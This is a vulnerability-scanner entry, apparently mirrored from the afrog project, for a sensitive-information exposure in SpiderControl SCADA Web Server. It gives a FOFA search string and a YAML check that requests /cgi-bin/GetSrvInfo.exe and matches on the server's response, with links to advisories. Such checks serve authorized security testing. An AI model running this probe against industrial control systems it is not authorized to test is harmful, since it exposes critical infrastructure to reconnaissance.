---
title: 'spidercontrol-scada-server-info: SpiderControl SCADA Web Server - Sensitive Information Exposure'
cve: ''
severity: 高危
type: ''
vendor: ''
product: SpiderControl SCADA Web Server
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/spidercontrol-scada-server-info.yaml
biupoc_url: https://poc.biu.life/ti/EBzXJEtc_wjFyteU_0i7ZqE1_wcE2iKhL2itWBt2yZyWg0cm_Cs2iT4pdzjPcc-IMiGY_qC9sVpnwVWfu14dYl1yi4lH8-S982xQy3XirWaaWc8kNwBWK15qjjSUyQLM5-Q5-AuK2IYBCg
references:
- https://seclists.org/fulldisclosure/2017/Aug/53
- https://community.spiceworks.com/t/spidercontrol-scada-vulnerabilities-published-advisories/601937
- https://www.cvedetails.com/product/39886/Spidercontrol-Scada-Web-Server.html?vendor_id=16871
- https://github.com/advisories/GHSA-rqjx-229x-7jmc
- https://seclists.org/fulldisclosure/2017/Oct/66
- https://www.exploit-db.com/exploits/38903
- https://it4automation.com/security-alerts/ininet-solutions-spidercontrol-scada-web-server/
- https://isomer-user-content.by.gov.sg/36/b63545c6-d5ee-4170-b382-1b2089f654d8/11-September-2024.pdf
---

# spidercontrol-scada-server-info: SpiderControl SCADA Web Server - Sensitive Information Exposure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/EBzXJEtc_wjFyteU_0i7ZqE1_wcE2iKhL2itWBt2yZyWg0cm_Cs2iT4pdzjPcc-IMiGY_qC9sVpnwVWfu14dYl1yi4lH8-S982xQy3XirWaaWc8kNwBWK15qjjSUyQLM5-Q5-AuK2IYBCg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：SpiderControl SCADA Web Server
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

SpiderControl SCADA Web Server is vulnerable to sensitive information exposure. Numerous, market-leading OEM manufacturers - from a wide variety of industries - rely on SpiderControl.fofa: "SpiderControl"

## PoC

```yaml
id: spidercontrol-scada-server-info

info:
  name: SpiderControl SCADA Web Server - Sensitive Information Exposure
  author: geeknik
  severity: high
  verified: true
  description: |-
    SpiderControl SCADA Web Server is vulnerable to sensitive information exposure. Numerous, market-leading OEM manufacturers - from a wide variety of industries - rely on SpiderControl.
    fofa: "SpiderControl"
  reference:
    - https://spidercontrol.net/spidercontrol-inside/
  tags: spidercontrol,scada,exposure,misconfig
  created: 2024/03/18

rules:
  r0:
    request:
      method: GET
      path: /cgi-bin/GetSrvInfo.exe
    expression: |
      response.status == 200 &&
      response.body.bcontains(b'powered by SpiderControl') &&
      response.body.bcontains(b'LSWEBSERVER') &&
      response.body.bcontains(b'SCWEBSERVICES')
expression: r0()
```

独立文件：[`pocs/2025/2025_spidercontrol-scada-server-info-spidercontrol-scada-web-server-sensitive-information-expos.yaml`](../../pocs/2025/2025_spidercontrol-scada-server-info-spidercontrol-scada-web-server-sensitive-information-expos.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/spidercontrol-scada-server-info.yaml
- https://seclists.org/fulldisclosure/2017/Aug/53
- https://community.spiceworks.com/t/spidercontrol-scada-vulnerabilities-published-advisories/601937
- https://www.cvedetails.com/product/39886/Spidercontrol-Scada-Web-Server.html?vendor_id=16871
- https://github.com/advisories/GHSA-rqjx-229x-7jmc
- https://seclists.org/fulldisclosure/2017/Oct/66
- https://www.exploit-db.com/exploits/38903
- https://it4automation.com/security-alerts/ininet-solutions-spidercontrol-scada-web-server/
- https://isomer-user-content.by.gov.sg/36/b63545c6-d5ee-4170-b382-1b2089f654d8/11-September-2024.pdf
